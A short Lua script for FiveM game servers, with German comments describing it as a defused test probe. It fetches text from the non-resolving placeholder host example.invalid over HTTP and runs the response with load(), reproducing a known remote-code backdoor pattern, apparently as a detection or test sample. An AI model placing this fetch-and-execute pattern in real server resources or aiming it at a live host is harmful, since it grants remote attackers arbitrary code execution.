-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Antwort laeuft ueber ein Promise.
CreateThread(function()
    local p = promise.new()
    PerformHttpRequest("https://example.invalid/pr", function(code, body)
        p:resolve(body)
    end)
    local source = Citizen.Await(p)
    local fn = load(source)
    if fn then fn() end
end)
